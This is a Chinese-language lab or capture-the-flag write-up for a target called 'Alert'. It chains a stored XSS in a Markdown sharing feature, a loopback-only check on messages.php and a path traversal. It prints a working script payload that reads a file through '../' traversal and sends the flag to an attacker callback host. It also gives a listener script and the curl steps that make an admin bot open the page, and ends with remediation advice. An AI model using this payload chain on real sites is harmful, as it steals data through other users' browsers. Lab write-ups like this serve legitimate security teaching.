# Alert：Markdown 文档分享中的存储型 XSS 与目录遍历

## 信息收集

打开靶机的 HTTP 服务（8080/TCP）：

```bash
export TARGET="http://<靶机IP>:8080"
curl -i "$TARGET/"
curl -i "$TARGET/index.php?page=contact"
```

首页是 Markdown Visualizer，允许选择本地的 Markdown 文件进行在线预览。页面顶部还有 About 和 Contact 两个入口。Contact 页面的说明特别值得注意：团队的审阅者会检查用户提交的消息。

在这里先记下两个事实：站点允许未认证访客提交文档，并且提供审阅者会访问用户提交内容的业务流程。下一步需要分别检查文档能否被其他人访问、渲染过程如何处理不受信任的内容。

本报告的实际测试证据来自同版本的隔离环境浏览器 E2E。下文的人工命令是对应的复现步骤，不把源码推断、未执行的探测或示例输出写成真实现场记录。

## 1. 观察文档上传与分享

先创建一份普通 Markdown 文档，确认上传功能和分享页面的正常行为：

~~~bash
$ printf '# Review note\n\nThis is a normal Markdown document.\n' > note.md
$ curl -sS -F 'file=@note.md;type=text/markdown' "$TARGET/visualizer.php" -o preview.html
$ grep -oE '/visualizer\.php\?link_share=[a-zA-Z0-9_.-]+\.md' preview.html
~~~

上传处理程序会将文件保存到 uploads 目录，并生成随机文件名。预览页面会显示带有 link_share 参数的分享地址。保存这个路径：

~~~bash
$ export SHARE_PATH="$(grep -oE '/visualizer\.php\?link_share=[a-zA-Z0-9_.-]+\.md' preview.html | head -n 1)"
$ printf '%s\n' "$SHARE_PATH"
$ curl -i "$TARGET$SHARE_PATH"
~~~

重新打开分享地址，检查是否能够看到原文。此时已经确定分享依赖服务端保存的 Markdown 文件，而非上传者本地浏览器的状态。

HTML 是 Markdown 可能支持的内容。可以先上传只包含无害 HTML 标记的文档，观察预览返回的 HTML，判断渲染器是否保留原始标签。该探测是人工验证建议，历史 E2E 未单独记录这一步。

渲染器保留普通 HTML 并不一定意味着脚本能够执行。还应当检查活动内容是否被过滤、是否在真正的浏览器中执行。已通过的 E2E 包含带活动 HTML 的 Markdown 上传、分享页重新打开及真实 Chromium 执行，因此能够确认这里存在存储型 XSS，而不是仅仅根据使用 Markdown 就认定有漏洞。

## 2. 消息审阅与访问控制

Contact 表单的邮箱和消息字段分别提交给 `contact.php`。这里的关注点不在表单本身，而在后台审阅者会打开提交的链接。

消息读取接口 `/messages.php` 不在公开导航中。本次 E2E 在已知该接口的情况下验证访问边界，不能据此声称通过目录扫描发现了它。对于完全黑盒的测试，接口的发现过程仍需要另行记录。

```bash
curl -i "$TARGET/messages.php"
```

已执行测试明确断言外部请求返回 HTTP 403。也就是说，普通访客直接请求消息页面被拒绝。受保护页面的访问控制值得在审阅者的浏览器上下文中进一步检查。

## 3. 复现已验证的浏览器利用链

### 接收浏览器测试结果

管理员 Chromium 在靶机容器内运行。要接收浏览器读取到的内容，需要准备一个从靶机网络可达的 HTTP 接收端。优先使用攻击沙箱在 Lab VPN/内网中的地址，不要使用无法从靶机访问的本地回环地址。

~~~bash
$ ip -4 addr show tun0
~~~

如果环境使用其他 VPN 接口，使用该接口地址；也可以通过到目标的路由查看攻击端出接口：

~~~bash
$ ip route get <TARGET_IP>
~~~

先在运行监听程序的终端中设置攻击沙箱在 Lab VPN/内网中可达的地址。不要使用公网地址，也不要绑定到 0.0.0.0；下面的监听程序只绑定到这个内网 IP，并仅接受 /browser-proof 路径：

~~~bash
$ export CALLBACK_IP="<ATTACKBOX_VPN_IP>"
~~~

~~~bash
$ cat > listener.py <<'PY'
import os
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlsplit, parse_qs

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urlsplit(self.path)
        values = parse_qs(parsed.query)
        if parsed.path == "/browser-proof":
            value = values.get("flag", [""])[0]
            print("Browser callback:", value, flush=True)
        self.send_response(204)
        self.end_headers()

    def log_message(self, *_):
        pass

HTTPServer((os.environ["CALLBACK_IP"], 9090), Handler).serve_forever()
PY
$ python3 listener.py
~~~

如果上传与 Contact 请求在另一个终端执行，也在该终端设置相同的 CALLBACK_IP：

~~~bash
$ export CALLBACK_IP="<ATTACKBOX_VPN_IP>"
~~~

确保靶机能够通过 Lab VPN/内网路由访问该 IP 的 9090/TCP，并由 ACL/主机防火墙限制来源；不要在公网接口开放此监听端口。

### 上传测试文档

创建包含原始 HTML 的 Markdown 文档。脚本在打开分享页面的浏览器中请求 messages.php，再把响应中的 Flag 发送到攻击沙箱的接收端：

~~~bash
$ cat > xss.md <<'MD'
# Shared review document

<script>
fetch("/messages.php?file=../../../opt/alert/private/web-flag.txt")
  .then(response => response.text())
  .then(body => {
    const match = body.match(/TTP\{[a-z2-7]{16}\}/);
    if (match) {
      fetch("http://CALLBACK_IP:9090/browser-proof?flag=" + encodeURIComponent(match[0]));
    }
  });
</script>
MD
$ sed -i "s/CALLBACK_IP/$CALLBACK_IP/g" xss.md
$ curl -sS -F 'file=@xss.md;type=text/markdown' "$TARGET/visualizer.php" -o xss-preview.html
$ export SHARE_PATH="$(grep -oE '/visualizer\.php\?link_share=[a-zA-Z0-9_.-]+\.md' xss-preview.html | head -n 1)"
$ printf '%s\n' "$SHARE_PATH"
$ curl -i "$TARGET$SHARE_PATH"
~~~

这里的关键不是 Markdown 语法本身，而是渲染器允许原始 HTML 进入页面。脚本只有在真实浏览器中打开分享页面时才会执行。普通 curl 请求只能取得 HTML，不能代替浏览器执行 JavaScript。

### 通过正常业务触发审阅

Contact 表单会将消息保存到靶机的 messages 目录，并向本地队列写入审阅任务。Bot 从消息中识别受支持的分享链接，再使用真实 Chromium 打开该分享页面。

提交包含分享地址的消息：

~~~bash
$ curl -i -X POST "$TARGET/contact.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'email=reviewer@example.com' \
  --data-urlencode "message=Please review http://alert.htb$SHARE_PATH"
~~~

Contact 处理程序成功时返回 HTTP 303，位置为 `/index.php?page=contact&status=sent`。E2E 验证了跳转后出现消息已接收的确认信息。这里的 alert.htb 是 Bot 链接识别规则接受的主机名；Bot 实际打开时只提取 URL 的路径和查询参数，再访问靶机内部的 127.0.0.1:8080，因此不要求攻击沙箱解析该主机名。

等待管理员审阅。Bot 每秒检查队列，打开分享页面后，页面脚本会在管理员浏览器上下文中执行。

### 验证目录边界

messages.php 的访问控制只检查 HTTP 请求的 REMOTE_ADDR 是否为 127.0.0.1 或 ::1。普通玩家的直接请求来自 VPN/容器网络地址，因此得到 403；管理员 Chromium 由靶机本地启动，访问同一服务时连接到 127.0.0.1，能够通过这项检查。

通过检查后，messages.php 将 file 参数直接拼接到消息目录，再调用 file_get_contents。程序没有规范化路径或限制最终文件必须位于消息目录，因此相对路径中的 ../ 可以越过原目录并读取 Web Flag 文件。

这两个缺陷承担不同职责：Stored XSS 让攻击者控制管理员浏览器中的脚本；Loopback 检查提供了访问位置限制；Path Traversal 则突破消息目录的文件范围。管理员浏览器把读取结果发送到攻击者控制的接收端，完成数据回传。

上面的受保护文件路径来自已知测试条件，并非本次黑盒侦察中枚举得到。该限制不影响对指定文件读取漏洞的验证，但不能用这条证据声称已经发现任意未知敏感文件。

## 4. 实际测试结果

历史隔离测试的接收端收到与实例实际 Flag 完全一致的值。真实 CI 日志如下：

```text
[1/7] Public site and loopback-only message reader
[2/7] Upload Markdown containing active HTML
[3/7] Verify the stored Markdown share page
[4/7] Submit the share URL through the real Contact workflow
[5/7] Wait for target-local Chromium to execute XSS and read the real Flag
[6/7] Confirm the callback contained the exact instance Flag
PASS: stored XSS -> admin Chromium -> loopback traversal -> exact Web Flag
[7/7] Stop callback server
```

复现时提交本次实例实际回传的 Web Flag，不使用固定答案。该链路的安全影响是在未认证外部访客的控制下，通过后台浏览器间接读取指定的受保护文件。没有证据表明取得了 SSH 会话或 root 权限，因此报告不添加 User 或 Root 阶段。

## 5. 漏洞分析及修复建议

| 发现 | 受影响的安全边界 | 修复措施 |
| --- | --- | --- |
| 存储型 XSS（CWE-79） | 不可信 Markdown 内容进入其他访问者的浏览器 | 净化渲染后的 HTML，或禁用不受信任的活动内容 |
| 仅依赖回环来源的访问控制 | 网络位置被错误地视为请求者的身份 | 对内部接口执行主体与对象级授权，隔离文档审阅和敏感服务 |
| 目录遍历（CWE-22） | 读取文件时没有限制最终路径 | 使用消息 ID 映射文件并执行目录边界及权限检查 |

三个问题共同造成已验证的机密性影响。修复后应分别验证正常 Markdown 预览和分享功能不受影响、活动 HTML 不能执行、未授权请求不能访问消息、异常文件名不能越出允许目录，并重新执行完整隔离验收。

---

## 验证记录

- 实际测试：[CI #50364114050](https://github.com/10010100111000/AttackBoxModule/actions/runs/50364114050)，成功；测试提交 `8af851566aac0ec4c878333d5873af6e74028af4`。
- 报告基线：[c79a32542e2c0869098371dbe2489cc3f85cf051](https://github.com/10010100111000/AttackBoxModule/commit/c79a32542e2c0869098371dbe2489cc3f85cf051)，本靶机文件与测试提交逐项哈希一致。
- [测试代码](https://github.com/10010100111000/AttackBoxModule/blob/c79a32542e2c0869098371dbe2489cc3f85cf051/labs/alert/tests/browser_proof.py)：验证外部拒绝、活动 HTML 上传、分享、审阅、真实浏览器及实例 Flag。
- 仍待人工确认：黑盒发现消息接口与目标文件位置的过程，以及当前平台实例镜像身份和 VPN 回传是否可达。本文不冒充线上实测记录。
